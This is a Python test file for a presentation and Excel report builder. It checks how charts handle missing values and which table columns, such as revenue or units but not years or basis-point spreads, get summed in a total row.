def test_a_deck_line_has_a_gap_and_a_waterfall_no_bar_for_a_missing_value(monkeypatch: pytest.MonkeyPatch) -> None:
    from sandbox_mcp.pptx_builder import _render_chart_png, resolve_theme

    theme = resolve_theme("institutional")
    # The key is missing in the first row, which is no reason to drop the series.
    line = {"type": "line", "xKey": "y", "data": [{"y": "a"}, {"y": "b", "v": 2}, {"y": "c", "v": 3}]}
    [[first, *rest]] = _chart_drawing(lambda: _render_chart_png(line, 5_000_000, 3_000_000, theme), monkeypatch, "plot")
    assert math.isnan(first) and rest == [2, 3]
    steps = {"type": "waterfall", "labels": ["Start", "Price", "FX"], "series": [{"name": "v", "values": [10, None, -4]}]}
    assert _drawn_bars(monkeypatch, lambda: _render_chart_png(steps, 5_000_000, 3_000_000, theme)) == [(0, 10), (6, 4)]


def test_a_chart_without_any_value_is_not_drawn() -> None:
    from sandbox_mcp.pptx_builder import _render_chart_png, resolve_theme

    chart = {"type": "bar", "labels": ["a", "b"], "series": [{"name": "v", "values": [None, "n/a"]}]}
    assert _render_chart_png(chart, 5_000_000, 3_000_000, resolve_theme("institutional")) is None


@pytest.mark.parametrize(
    ("header", "values", "adds"),
    [
        ("Year", [2024, 2025], False),
        ("Vintage year", [2019, 2021], False),
        ("Rank", [1, 2], False),
        ("Leverage", [4.1, 5.2], False),
        ("EV/EBITDA", [11.0, 9.5], False),
        ("Share price", [102.5, 88.0], False),
        ("Year 1", [100, 120], True),
        ("FY2024", [2010.0, 1990.0], True),
        ("Revenue", [10, 20], True),
        ("Gross margin", [1200.0, 900.0], True),  # in dollars
        ("% of total", [0.4, 0.6], True),
        ("Units", [2000, 1950], True),
        ("Amount due", [2000, 1950], True),
        ("Due", [2027, 2030], False),
        ("BP", [40.0, 60.0], True),
        ("BP plc", [40.0, 60.0], True),
        ("Spread (bp)", [450, 500], False),
        ("Change bps", [25, 50], False),
    ],
)
def test_only_columns_that_add_up_are_totalled(header: str, values: list[float], adds: bool) -> None:
    assert ch.adds_up(header, values) is adds


def test_the_total_row_leaves_out_years_unless_asked(tmp_path: Path) -> None:
    rows = [{"Fund": "A", "Year": 2023, "Commitment": 10.0}, {"Fund": "B", "Year": 2024, "Commitment": 20.0}]
    rep = ch.ExcelReport("Funds")
    ws = rep.add_sheet("S")
    hdr, end = rep.add_table(ws, rows, total_row=True)
    assert ws.cell(row=end, column=2).value is None
    assert ws.cell(row=end, column=3).value == f"=SUM(C{hdr + 1}:C{end - 1})"
